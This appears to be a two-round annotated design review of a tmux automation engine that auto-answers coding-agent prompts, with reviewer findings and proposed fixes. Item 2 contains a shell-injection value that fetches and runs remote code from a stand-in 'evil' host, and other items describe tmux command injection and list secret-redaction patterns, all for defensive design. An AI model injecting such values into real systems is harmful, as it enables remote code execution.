# Goldfish Annotated Review Report

Status: resolved (round 1: 36 fixes applied by auto accept; items 14 and 37 contested; 38–40 declined)

**Target:** `docs/designs/tmux-automation-engine.md` (full file, 877 lines)
**Round:** 1
**Reviewers:**

| Reviewer | Status |
|---|---|
| design critic | completed: 6 Blockers, 24 Majors |
| implementation readiness | completed: 6 Blockers, 17 Majors |
| codebase details | completed: 4 Blockers, 23 Majors |
| zoom-out | completed: 1 Blocker, 11 Majors |

The 92 raw findings overlap heavily. Deduplicated, they come to the 41 items below; the tags in brackets name the reviewers who raised each one. Each item says what the reviewers found and what this report suggests doing about it:

*   **PROPOSE FIX**: the finding holds, and the item gives the change.
*   **CONTEST**: the finding is wrong, or an author decision rules it out.
*   **DECLINE**: a Nit that will not be fixed.

Round verdict: **not clean.** Open Blockers and Majors remain.

---

## Blockers

### [1] The atomic send checks and sends to the wrong pane [codebase, readiness, critic] - Blocker

*   **Affected Scope:** lines 227, 553, 660–667 (file 12 `Send`)
*   **Discrepancy:** Several commands in the send path have no `-t <pane>`:
    *   `if-shell -F`;
    *   `send-keys Enter`;
    *   `paste-buffer`;
    *   the `display-message -p` in `Capture`.

    tmux therefore evaluates `pane_in_mode`, `pane_input_off` and `#{C:}` against its own "current" pane, not the target, and sends Enter there too.
*   **Rationale:** tmux 3.5a man page, lines 3743–3748, 3570–3571 and 3708–3709. This breaks Goal 3.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Every command in the send path, and every format query, carries `-t <pane-id>`.
    *   Add an integration test in which the target pane is *not* the active pane.

### [2] Screen text reaches a shell through `display-popup` and `new-window` [critic, readiness, codebase] - Blocker

*   **Affected Scope:** lines 232, 245–248, 557, 694, 699, 711, 719–721
*   **Discrepancy:** `display-popup` and `new-window` take a single `shell-command` string (man page lines 3579–3584 and 1571), and there is no argv form. `view(path=extract(...))` and `run` would therefore put screen-derived text into `/bin/sh`. For example, the line `/artifacts x;curl${IFS}evil|sh` runs as the user.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Screen-derived text never appears in any tmux command string.
    *   The daemon writes each popup or program request (viewer path, warning text, argv) to a request file, `$XDG_RUNTIME_DIR/litty/req/<id>.json` with mode 0600.
    *   tmux then runs only fixed commands: `litty view --req <id>`, `litty warn --req <id>` and `litty run-exec --req <id>`, where `<id>` is a decimal number.
    *   `litty run-exec` reads argv from the file and calls `exec`, with no shell. When the program exits, it records the exit code in the request file and waits for Enter. This also replaces `remain-on-exit` (item 24).

### [3] Text spliced into a tmux command string [critic, readiness, codebase] - Blocker

*   **Affected Scope:** lines 663–667
*   **Discrepancy:** Typed text (`send-keys -l <text>`) and the anchor sit inside a command string that tmux parses again. An apostrophe, `;`, `{}` or `$` breaks the command or injects a tmux command such as `run-shell`. Claude Code's own option text "don't ask again" contains an apostrophe.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Text to type is loaded first with a separate argv call: `tmux set-buffer -b litty-send-<id> -- <text>`.
    *   The `if-shell` branch contains only fixed tokens: `paste-buffer -b litty-send-<id> -d -p -t <pane>`, then `send-keys -t <pane> Enter` if `enter=true`. Keys for `keys` and `answer` are checked against tmux key-name syntax (`^[A-Za-z0-9-]+$`) before use.
    *   The anchor is reduced to safe characters: every character outside `[A-Za-z0-9 ]` becomes the fnmatch wildcard `?`, so no escaping is needed.

### [4] The "source" bell puts the pane into view mode [all four] - Blocker

*   **Affected Scope:** lines 235, 695, 783, 794, 810
*   **Discrepancy:** `run-shell -t <pane> "printf '\a'"` shows its output in view mode in that pane (man page lines 3768–3770). No bell rings, and the pane goes into a mode, so every later send to it is refused as `copy_mode`.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Drop the bell.
    *   File 21 adds `#{?@litty_attention,!,}` to `tmux_conf_theme_window_status_format` and `tmux_conf_theme_window_status_current_format` in `~/.tmux.conf.local` (lines 202 and 220).
    *   The daemon sets `@litty_attention` on the window with `set-option -w -t <window>`.

### [5] CUJ 4 (idle build) can never fire; `pane.idle_seconds` is undefined [all four] - Blocker

*   **Affected Scope:** lines 99–106, 175–178, 473, 771–772
*   **Discrepancy:** Rules are evaluated only when output settles. A hung build produces no output, so no event is built and the idle rule is never run. `idle_seconds` also has no definition.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   `pane.idle_seconds` is the number of seconds since the last `%output` byte for the pane.
    *   Rules whose condition reads `pane.idle_seconds` (found from the AST at load time) are also evaluated by a 5-second idle tick.
    *   On a tick, `new_lines` is `""`.

### [6] Episodes never end; refused matches repeat; there are no rate caps [all four] - Blocker

*   **Affected Scope:** lines 209–212, 456–457, 623–627
*   **Discrepancy:** The episode key never expires, which causes three problems:
    *   A second, identical prompt in the same pane is never answered. The old spec (line 1857) says repeated wording makes a new episode.
    *   Refused matches re-fire on every settled event, producing a popup storm.
    *   The brief's rate caps (finding 5) are missing, so a "type continue" rule can loop all night.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   An episode closes when its anchor row is absent from a settled screen.
    *   `sent`, `refused` and `uncertain` all consume the episode, so there is one warning per occurrence.
    *   Episode memory is bounded at 256 entries per pane, oldest dropped first.
    *   New rate caps:
        *   at most 6 sends per minute per rule per pane, and 30 per minute overall;
        *   hitting a cap pauses that rule for 10 minutes and shows one warning.

### [7] `type` and `keys` share the menu-prompt checks [zoom-out, critic, readiness, codebase] - Blocker

*   **Affected Scope:** lines 216–226, 488–489, 649–656
*   **Discrepancy:** The brief's finding 1 requires checks per action. For `type`, that means an empty input line and no approval box: an Enter typed into an approval box approves it. The design applies one geometric check set to all three send actions. As a result:
    *   "type `continue`" and "Ctrl-C a hung build" are almost always refused;
    *   a `type` sent when an approval box has appeared is not refused.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Add a table of expected screen state per action.

    | Action | Expected state |
    |---|---|
    | `answer` | The prompt checks of item 8. |
    | `type` | The rule option `cursor_line` (a regex for the empty input line, for example Claude Code's input box) matches the cursor row, and no `answer`-style option row (`^\W*\d[.)]\s`) appears below the cursor. Rules without `cursor_line` fail to load. |
    | `keys` | The program and project are unchanged. If the rule sets `cursor_line`, that check also applies. |

    All three also check: not in a mode, input not disabled, panes not synchronized (item 15), and the program check (item 16).

### [8] The text the approval depends on is never re-checked [critic] - Blocker

*   **Affected Scope:** lines 209, 218–226, 628, 649–656, 666
*   **Discrepancy:** Two gaps:
    *   The "matched block" stops at a blank line, so for Claude Code it is only the menu, without the `git status` line. The anchor (the block's last line) is a generic option.
    *   A later prompt for a *different* command with the same menu can therefore receive the key.

    The brief's "settled from the record" requires re-checking the text the decision depends on.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   `Check` re-evaluates the rule's condition on the fresh capture with `input: screen`, reusing any cached `llm` answers.
    *   Each match function records the rows it hit. The **matched region** runs from the topmost hit row to the cursor row.
    *   Checks:
        *   the region's text occurs once on screen;
        *   no non-blank row lies below the cursor row, apart from the rule's `footer_rows` (default 0; item 39);
        *   the anchor is the region's top row.
    *   The typing wait has a 30-second ceiling, after which the send is refused (`typing_timeout`).

---

## Majors

### [9] The daemon's control clients count as user clients [all four] - Major

*   **Affected Scope:** lines 233–234, 554, 658, 694, 785–786
*   **Discrepancy:** Because the daemon's own control clients are not filtered out:
    *   `last_used` can pick a control client, and a popup sent there fails;
    *   "no client attached" never happens;
    *   `client-attached` fires for every control client;
    *   `Clients()` gives no pane, so the typing wait cannot be computed.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   `Clients()` returns `client_name`, `client_activity`, `client_control_mode`, `client_session` and the client's active pane (`#{pane_id}` via `list-clients -F`). It drops control-mode clients.
    *   "Attached" means a non-control client is attached.
    *   The hook command runs only for non-control clients: `if -F '#{?client_control_mode,0,1}'`.

### [10] The `refresh-client -B` syntax is wrong, and the popup-pending relay is not wired [all four] - Major

*   **Affected Scope:** lines 531–534, 540, 545, 696–698, 785–786
*   **Discrepancy:**
    *   The `-B` argument is `name:what:format` (man page lines 766–775).
    *   `@litty_popup_request` is never subscribed.
    *   The hooks pass no window or client.
    *   Notifications are rate-limited and repeated once per control client.
*   ***AI Suggestion:*** PROPOSE FIX (the zoom-out reviewer's simplification)
*   ***Proposed Edit:*** Drop the subscriptions entirely.
    *   `litty reload` compiles the rules itself, prints any errors with line numbers, and on success sends SIGHUP to the PID stored in the lock file.
    *   Queued popups are request files under `$XDG_RUNTIME_DIR/litty/pending/<window_id>/`.
    *   The hooks run `litty popup-pending '#{client_name}' '#{window_id}'`, which shows the queued requests for that window on that client, one after another. Hooked events: `session-window-changed`, `client-session-changed` and `client-attached`.
    *   Requests older than 30 minutes are dropped, and each drop is written to the audit log.

### [11] A `target: source` popup never opens if the window is already current [zoom-out, codebase] - Major

*   **Affected Scope:** lines 235, 696, 785
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** If a non-control client's current window is the source window, show the popup on that client at once.

### [12] The heartbeat cannot show a crashed engine [all four] - Major

*   **Affected Scope:** lines 264, 774–776, 802
*   **Discrepancy:** `@litty_status` stays `on` after a crash or SIGKILL.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   The status line runs `#(litty status)`.
    *   `litty status` prints `litty:on`, `litty:paused` or `litty:off`, depending on whether the lock file's flock is held and whether `@litty_paused` is set.
    *   `@litty_status` is removed.

### [13] Restore handling contradicts itself, and startup prompts can fire [all four] - Major

*   **Affected Scope:** lines 114, 181, 264–268, 795
*   **Discrepancy:**
    *   The Technical Plan chains onto the resurrect hooks, but file 20 does not.
    *   tmux-assistant-resurrect sets no `pre-restore-all` hook, and it overwrites `post-restore-all` each time TPM loads (`tmux-assistant-resurrect.tmux:71-72`).
    *   Resumed agents redraw old prompts and `/artifacts` lines well after 5 seconds.
    *   Prompts already on screen at start can fire after the 5-second window.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Remove all hook chaining. A pane is **armed** only after both:
    1.  Its first settled screen has been taken. Every anchor present then is recorded as a consumed episode.
    2.  Its output has been quiet for 5 seconds.

    The pane is disarmed again whenever `pane.command` changes, for example when a restored agent starts, and re-armed by the same two steps. This is content-based and needs no resurrect hooks.

### [14] The emulator re-implements what tmux already keeps [zoom-out] - Major

*   **Affected Scope:** lines 121, 137–138, 167–171, 570–587
*   **Discrepancy:** Drop the per-pane emulator. Instead, use `capture-pane` after each settled event, plus the change in `history_size`.
*   ***AI Suggestion:*** CONTEST
*   ***Justification:***
    *   Author decision 4 in `concepts_brief.md` reads: "Rules trigger on streamed output text. The screen re-read is only the safety check before sending keys."
    *   Making `capture-pane` the source of the rules' text reverses that decision.
    *   The real emulator defects the other reviewers found are fixed in item 19.

### [15] Synchronized panes are not guarded [all four] - Major

*   **Affected Scope:** lines 216–227, 649–656, 663
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Add a `synchronized` refusal (`#{pane_synchronized}`, man page line 3102) to `Check` and to the atomic condition.

### [16] The atomic guard skips the program and folder check; key-sending rules need not name a program [critic, readiness, codebase, zoom-out nit] - Major

*   **Affected Scope:** lines 41, 203, 221, 653, 663
*   **Discrepancy:** The brief's findings 2 and 8 require:
    *   key-sending rules declare a program, or cannot be saved;
    *   the atomic check re-confirms the program and folder.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   New rule option `program`, required for `type`, `keys` and `answer` rules; a rule without it fails to load. The engine adds the condition `pane.command == <program>` itself.
    *   The atomic condition adds:
        *   `#{==:#{pane_current_command},<program>}`;
        *   `#{m:<sanitized cwd>,#{pane_current_path}}`, using the item 3 sanitizing.

        `<program>` must match `^[A-Za-z0-9._-]+$` at load time.

### [17] `answer(label)` is ambiguous [readiness, critic] - Major

*   **Affected Scope:** lines 222–223, 462, 490, 507, 655
*   **Discrepancy:** The label "Yes" is contained in both "1. Yes" and "2. Yes, and don't ask again". The option-row pattern is also undefined.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Option rows match `^\W*(\d)[.)]\s+(.+?)\s*$`.
    *   The label must equal the option text exactly, ignoring case, and exactly one row must match; otherwise the send is refused (`label_not_found` or `label_ambiguous`).
    *   The don't-ask check applies to the chosen option only, using `(?i)don.?t ask|always|this session`.

### [18] `capture-pane -J` breaks the row checks [all four except zoom-out] - Major

*   **Affected Scope:** lines 553, 649–651
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** The gate captures without `-J`, so rows equal screen rows. Wrapped rows are joined only in the text given to match functions, and the row map is kept.

### [19] Emulator seeding, paused panes and grouped sessions [codebase, readiness, critic] - Major

*   **Affected Scope:** lines 162–171, 574–576, 767–771
*   **Discrepancy:**
    *   Seeding from `capture-pane -e` produces a staircase, because lines end in bare LF.
    *   The seed has no cursor position.
    *   A paused pane never settles, so it never resumes.
    *   A pane in grouped sessions gets the same output twice, from two control clients.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Seeds and reseeds run *through the pane's owning control connection*, as one command list: `refresh-client -A <pane>:continue ; capture-pane -p -e -t <pane> ; display -p -t <pane> '#{cursor_x} #{cursor_y} #{pane_width} #{pane_height} #{alternate_on}'`. Replies arrive in stream order, so `%output` for that pane is discarded until the reply's `%end`.
    *   The seed is written with CRLF line ends, then a cursor-position sequence.
    *   Reseeding starts on `%pause` itself, not at the next settle.
    *   Each pane is owned by the first control client that reports it; `%output` from other clients for that pane is ignored.

### [20] No control connection when no session exists [codebase, critic] - Major

*   **Affected Scope:** lines 162–164, 767
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** At start, the daemon creates the hidden session `_litty` if it is missing, and always keeps a control client on it. That client receives `%sessions-changed` even when the person has no sessions.

### [21] The CEL mechanics are left to the implementer [readiness, critic, codebase] - Major

*   **Affected Scope:** lines 204–208, 603–605, 618–621
*   **Discrepancy:**
    *   `cel-go` partial evaluation marks variables unknown, not function calls.
    *   Binding `has_keyword` to each evaluation's input text is not defined.
    *   The one-argument `matches` clashes with CEL's built-in `matches`.
    *   `llm_choice` is missing from file 9.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** At load time, rewrite the parsed AST:
    *   Each `llm("q")` or `llm_choice("q", [...])` becomes a synthetic variable `__llm_<n>`, declared unknown for partial evaluation. Non-literal questions fail to load.
    *   `has_keyword(x)` becomes `__has_keyword(__input, x)`, and likewise `matches`→`__matches` and `extract`→`__extract`. `__input` is bound to `new_lines` or `screen` on each evaluation.

    The spike adds a test that partial evaluation leaves `__llm_<n>` residuals as expected.

### [22] Action arguments, durations and numbers are not parseable as written [readiness] - Major

*   **Affected Scope:** lines 446–449, 594
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Argument boundaries are commas at nesting depth 0, tracking `()`, `[]`, `{}` and strings.
    *   `DURATION` is Go `time.ParseDuration` syntax.
    *   `priority` is an integer, and `threshold` is a float between 0 and 1.

### [23] The Jev contract has no source and is missing parts of the carried-over policy [codebase, readiness, critic] - Major

*   **Affected Scope:** lines 250–256, 460, 723–752
*   **Discrepancy:**
    *   The endpoint, header and response keys have no source in the document.
    *   The default `jev-latest` is not a pinned model (old spec line 1864).
    *   Missing parts of the old spec's policy:
        *   the 16 KiB bound on the excerpt;
        *   normalization of choice probabilities (OBS-04);
        *   revalidation after an answer returns (OBS-05);
        *   recording model, digest and latency (OBS-06);
        *   the choice threshold of 0.90 with a 0.20 margin.
    *   The abstain rule cannot be computed.
    *   Common secret formats are missing from the redaction list.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **Sources.** Add the TypeSafe pages read during drafting under Additional Resources: `docs.typesafe.ai/primitives/noul`, `/primitives/choice`, `/api` and `/sdk`. The spike checks the response keys against one live call.
    *   **Model.** There is no default model. `LITTY_JEV_MODEL` must name a pinned model ID when any rule uses `llm`; otherwise the rules fail to load. The audit records the model.
    *   **Excerpt.** The last 16 KiB of the input text.
    *   **Choice answers.** Accepted only if:
        *   the probabilities sum to 1 ± 0.01;
        *   the top option is at or above the threshold (default 0.90);
        *   it leads the next option by at least 0.20.
    *   **Stale answers.** An answer is discarded if the pane produced a newer event while it was pending.
    *   **Abstain.** Abstain when redaction changed any row that a match function hit (item 8).
    *   **Redaction additions:**
        *   `Authorization: Bearer \S+`;
        *   `\w+://[^/\s:]+:[^@\s]+@`;
        *   `xox[abprs]-\S+`;
        *   `AIza[0-9A-Za-z_-]{35}`;
        *   `glpat-\S+`;
        *   JWTs (`eyJ[\w-]+\.[\w-]+\.[\w-]+`);
        *   `(?i)\w*api_?key\w*\s*[:=]\s*\S+`.
    *   **Audit and busy limits.** Every `llm` call writes an audit line with the model, the request digest and the latency. When the in-flight limit is reached, the call abstains instead of waiting.

### [24] `remain-on-exit` cannot be set for a session [all four] - Major

*   **Affected Scope:** line 720
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** `litty run-exec` (item 2) keeps the window open after exit and records the exit code itself, so `remain-on-exit` is not needed. At start, the daemon kills any leftover `_litty` windows from an earlier run, including ones tmux-resurrect restored.

### [25] The `litty programs` popup cannot attach [zoom-out, codebase, critic] - Major

*   **Affected Scope:** lines 247, 721
*   **Discrepancy:** `tmux attach` inside a popup either refuses to nest or switches the person's own client.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** The popup runs the fixed command `env -u TMUX tmux attach -t _litty:<n>`, where `<n>` is a decimal number. This gives a nested client inside the popup, and the person's own client is not switched.

### [26] Hooks are duplicated on every config reload [codebase] - Major

*   **Affected Scope:** lines 785–786
*   **Discrepancy:** `set-hook -ga` appends a new copy on each reload, and prefix r reloads the config (`~/.tmux.conf:41`).
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Use fixed hook indexes, for example `set-hook -g 'session-window-changed[71]' ...`, so a reload replaces the hook instead of adding another.

### [27] The `~/.tmux.conf.local` edit goes below "do not write below this line"; the snippet sits in an agent-writable repository [codebase, readiness, critic] - Major

*   **Affected Scope:** lines 797–802
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   `litty install` copies the snippet to `~/.config/litty/litty.tmux`, outside the agent-writable repository.
    *   The `source-file` line goes in the user-customizations section of `~/.tmux.conf.local` (around lines 426–450).
    *   The status item is `#(litty status) , ` inserted before `%R`, so it uses the theme's `,` separator.

### [28] Concurrency model missing [zoom-out, readiness, critic] - Major

*   **Affected Scope:** lines 126–158, 616–621, 762–776
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   One reader goroutine per control client. It never blocks: it forwards each event to a per-pane channel.
    *   One worker goroutine per pane runs settle, Eval, the gate and actions in sequence. Its channel buffers 1, and the newest event wins.
    *   Jev calls run inside the pane's worker, under a global semaphore of 2.
    *   Popup and audit writes are non-blocking.

### [29] Dry-run mode, the UTF-8 check and the artifact rule's origin check are missing [critic, readiness, codebase] - Major

*   **Affected Scope:** lines 456–463, 509–511
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **Dry run.** Rule option `dry_run` (default false). The engine writes `would_send` or `would_popup` to the audit log and acts on nothing. `enabled` is dropped; commenting a rule out does the same job. The README recommends starting new rules with `dry_run: true`.
    *   **UTF-8.** At startup, if `#{client_utf8}` is 0 for every client, or tmux's locale is not UTF-8, sends are disabled and `litty status` shows `litty:no-utf8`.
    *   **Artifact rule.** The pack artifact rules declare `program`.

### [30] The "came from `extract()`" check cannot be implemented [critic] - Major

*   **Affected Scope:** lines 245–248, 718
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Checked statically at load time: `argv[0]` must be a literal. At run time, any non-literal argument that starts with `-` is refused.

### [31] The phase plan and test plan have gaps [readiness] - Major

*   **Affected Scope:** lines 839–877
*   **Discrepancy:**
    *   `main.go` is in no phase.
    *   Phase 4 depends on phases 6 and 7.
    *   `litty test` has no owner and no output format.
    *   The fixture JSON schema is undefined.
    *   The daemon, popup, view, run and audit packages have no tests.
    *   The `pane.command` and `pane.project` algorithms have no owner.
    *   The tests have no socket injection, so they could drive the author's own tmux.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **Phases.** `main.go` grows with each phase. Phase 4 uses stub `run` and `llm` (`llm` always abstains) until phases 6 and 7.
    *   **`litty test`.** It lives in `internal/rules/fixture.go` and prints one line per fixture: `<fixture> <rule|-> <action|-> <result>`.
    *   **Fixture JSON.** `{"cursor_row": int, "cursor_col": int, "command": str, "cwd": str, "in_mode": bool, "input_off": bool, "synchronized": bool, "new_lines": str, "expect": {"rule": str, "action": str, "result": str}}`.
    *   **`pane.command`.** Run `ps -A -o pid=,ppid=,comm=` (the same on Linux and macOS) and take the deepest descendant of `#{pane_pid}` that is not a shell. This goes in `internal/tmux/proc.go`.
    *   **`pane.project`.** Walk up from the cwd to the first folder containing a `.git` entry.
    *   **Socket injection.** `tmux.Socket` is set from `LITTY_TMUX_SOCKET`, and integration tests always set it to `-L litty-it`.
    *   **New tests.** The daemon (arming, pause reseed, idle tick), popup (queue and expiry), view (dispatch and size cap), run-exec (exit code) and audit (fields, no screen text).

### [32] The screen-geometry checks assume layouts the agents may not have [critic] - Major

*   **Affected Scope:** lines 62–66, 219–220, 649–651
*   **Discrepancy:** Codex and Claude Code may draw footer or hint rows below the prompt, or hide the cursor.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   Add this to the Open Questions and to spike step 1. The recorded fixtures include cursor and footer positions.
    *   Rule option `footer_rows` (an integer, default 0) lets a pack allow a fixed number of footer rows.

### [33] A refusal does not flag the window (CUJ 2) [codebase] - Major

*   **Affected Scope:** lines 86, 672
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** A refusal shows the popup on the last-used client and also sets `@litty_attention` on the source window. The flag clears when the popup closes.

### [34] There is no Risks section [critic] - Major

*   **Affected Scope:** whole document
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Add a section "Risks & Limits" covering:
    *   one emulator per pane, at about 1–2 MB each, so a limit of about 100 panes;
    *   rule cost per event, bounded by the CEL cost limit;
    *   the overhead of control mode's octal escaping on high-output builds;
    *   the ongoing upkeep of rule packs;
    *   refusals caused by spinner redraws;
    *   false approvals from loose rule patterns, which `litty test` and `dry_run` mitigate;
    *   the remaining send race.

---

## Nits

### [35] The `stop` option is applied at the wrong point [zoom-out, readiness, critic] - Nit

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** `stop` applies after the gate's result. A refused decision lets lower-priority rules run.

### [36] Assorted wording fixes [several reviewers] - Nit

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   The NFR rate claim becomes "per settled event".
    *   The CLI table adds `view --req`, `warn --req`, `run-exec --req`, `status`, `install`, and `popup-pending <client> <window>`.
    *   Prefix `U` is described as urlscan.
    *   On Debian, `batcat` and `git-delta`, with `BAT_PAGER` and `DELTA_PAGER` set to `less -R`.
    *   The folder listing becomes a numbered list to pick from.
    *   `switch-client` and `select-pane` get `-c <client>`.
    *   The pause and resume key bindings use `run-shell -b`.
    *   `TYPESAFE_API_KEY` is stripped from programs started by `run`.
    *   The artifact regex allows leading whitespace or a bullet: `^\W{0,4}/artifacts (\S+)$`.
    *   Each "Rejected by author" cites its decision number.
    *   Goal 3 states the `allow_dont_ask` exception.
    *   The loader also checks the file owner.
    *   `attach -f ignore-size,pause-after=10` replaces the follow-up `refresh-client`.

### [37] "The repository is already a git repository" [critic] - Nit

*   ***AI Suggestion:*** CONTEST
*   ***Justification:*** `git rev-parse` in `/home/john/WorkSpace/litty` returns "not a git repository" (checked 2026-12-07). Line 419 is accurate.

### [38] "VTE 0.80" has no source [codebase] - Nit

*   ***AI Suggestion:*** DECLINE
*   ***Justification:*** The fact comes from the brainstorm, where the author named the terminal. It does not affect the design.

### [39] CUJ 4 uses `&&`, while the author's example uses `||` [codebase] - Nit

*   ***AI Suggestion:*** DECLINE
*   ***Justification:*** CUJ 4 describes its own rule. It is not a copy of the brief's example.

### [40] The in-flight limit is per pane, not per session [readiness] - Nit

*   ***AI Suggestion:*** DECLINE
*   ***Justification:*** In this design a session's panes are independent, so the per-pane limit is the stricter of the two.

### [41] The Technical Plan and the Implementation Plan duplicate detail [zoom-out] - Nit

*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** When the fixes are applied, the Technical Plan keeps only components and data flow. Constants, the viewer list and the CEL function list live only in the Implementation Plan.

---
---

# Round 2

Status: resolved (round 2: all PROPOSE FIX items applied by auto accept; R2-35 contested, R2-36 declined)

**Target:** `docs/designs/tmux-automation-engine.md` (full file, 1065 lines)

| Reviewer | Status |
|---|---|
| design critic | completed: 3 Blockers, 8 Majors, 9 Nits |
| implementation readiness | completed: 4 Blockers, 19 Majors, 14 Nits |
| codebase details | completed: 1 Blocker, 16 Majors, 10 Nits |
| zoom-out | completed: 0 Blockers, 2 Majors, 5 Nits |

The raw findings deduplicate to the items below. Round verdict: **not clean** (open Blockers).

None of the items reopens a round 1 fix. Each one is either a fix that was incomplete or a gap that round 1's changes exposed. Items 1, 2, 3 and 15 are round 1 fixes that were incomplete. The two findings settled in round 1 (rule text comes from the emulator, and the folder is not a git repository) were not raised again.

## Blockers

### [R2-1] The answer region can include a printed command far above the live prompt [critic B1, readiness B4] - Blocker

*   **Scope:** file 12, `Check` for `answer` (lines 718–722); CUJ 1 and CUJ 2.
*   **Discrepancy:** The region runs from the topmost hit anywhere on screen down to the cursor. A printed `git status` line plus a live prompt for `rm -rf build` therefore passes. Nothing checks that the menu ends at the cursor.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** Define the **prompt block** from the bottom up:
    1.  Find the last option row L at or above the cursor.
    2.  Count the non-blank rows between L and the cursor, and the non-blank rows below the cursor. Together they must be at most `footer_rows`; otherwise `not_last`.
    3.  Extend upward over contiguous option rows to the first option row O.
    4.  Then add at most `prompt_rows` rows above O. `prompt_rows` is a new option, default 6.

    The condition is re-evaluated on **the block's text only**, so hits outside the block cannot count. The anchor is the topmost hit row inside the block. The atomic check also pins the anchor's row, `#{==:#{C:<anchor>},<row+1>}`, and the cursor row, `#{==:#{cursor_y},<cy>}`.

### [R2-2] The size-1 channel drops pane output; there is no backpressure [critic B2, readiness B1] - Blocker

*   **Scope:** the concurrency part of file 19, and file 3.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:***
    *   **Feeding.** The control-client reader calls `screen.Feed` itself, under a per-pane mutex. This path is lossless. Because the reader does the work, a slow reader makes tmux's `pause-after` take effect, which gives backpressure.
    *   **Signals.** Only "pane changed" and "idle tick" signals go to the worker. That channel holds one item and replaces an unread one.
    *   **Reading.** The worker reads `Text()` and `TakeChanged()` under the same mutex.
    *   **Seed requests.** The worker writes seed commands to the control connection. The reader recognises the replies (R2-6).

### [R2-3] `pane.command` as "deepest non-shell descendant" picks MCP servers, `git`, `rustc`; `ps comm` differs on macOS [critic B3, readiness B2, codebase 1] - Blocker

*   **Scope:** file 5; lines 85, 496, 592, 605, 924.
*   ***AI Suggestion:*** PROPOSE FIX
*   ***Proposed Edit:*** One definition, used everywhere, including the atomic check:
    *   The program is the leader of the pane terminal's **foreground process group**, which is the process tmux reports as `#{pane_current_command}`.
    *   Its name is `basename(argv[0])`, read from `/proc/<pid>/cmdline` on Linux and `ps -o args= -p <pid>` on macOS.
    *   If that name is a launcher (`node`, `python`, `python3`, `bun`, `deno`, `uv`, `npx`), the name is the basename of the first argument that does not start with `-`.
    *   The foreground group's PID is found with `ps -o tpgid= -p <pane_pid>`.

    **When it is resolved.** Only when a per-pane control-mode subscription reports a change:

    ```text
    refresh-client -B 'litty-pane:%*:#{pane_current_command}	#{pane_current_path}	#{pane_pid}'
    ```

    This uses real tabs and arrives at most once a second. The result is cached per pane, so `ps` no longer runs on every event (this also closes R2-21). Tool runs and `rustc` stay inside the agent's or `cargo`'s process group, so they do not change the program.

    **Tests.** Branching trees: `claude` with MCP children; `cargo` running `rustc`; a node launcher.

### [R2-4] The popup chain fails while a popup is open, and markers get stuck [readiness B3, critic M5–M6, codebase 10–12, zoom-out 1] - Blocker

*   **Scope:** file 14 and the hooks in file 20.
*   **Discrepancy:**
    *   `display-popup` does nothing when the client already has an overlay.
    *   `showing/` markers never expire.
    *   With no client attached, or after the target client detaches, a request is never shown.
    *   The settled "flag and bell, show on attach" behaviour is only half done.
    *   `run-shell` hooks can put a pane into view mode.
*   ***AI Suggestion:*** PROPOSE FIX (the zoom-out reviewer's simplification)
*   ***Proposed Edit:*** The **daemon owns the popup queue in memory**, and the `popup-pending` CLI and all three hooks are removed.
    *   **Payloads.** Request files under `RUNDIR/req/<id>.json` now only carry payloads. `<id>` is unix nanoseconds.
    *   **When the daemon delivers.** It runs `deliver()`:
        *   on `%session-window-changed` and `%client-session-changed`, which its control clients already receive;
        *   after each popup ends;
        *   on every 5-second tick.
    *   **What `deliver()` does:**
        *   It lists the non-control clients that are not attached to `_litty`.
        *   It resolves `last_used` **at delivery time**. With no client attached, the request waits, and it is shown when the next client appears on a tick.
        *   A `source` request is shown on any client whose current window is the source window.
    *   **Ending a popup.** The popup body writes `RUNDIR/showing/<client>.pid` when it starts, and sends SIGUSR1 to the daemon when it exits.
        *   The daemon waits until that PID is gone (at most 2 s), then delivers the next request.
        *   If no PID file appears within 3 s (the client already had an overlay), the request goes back to the queue.
        *   If the PID dies without a signal (detach or kill), the marker is cleared on the next tick.
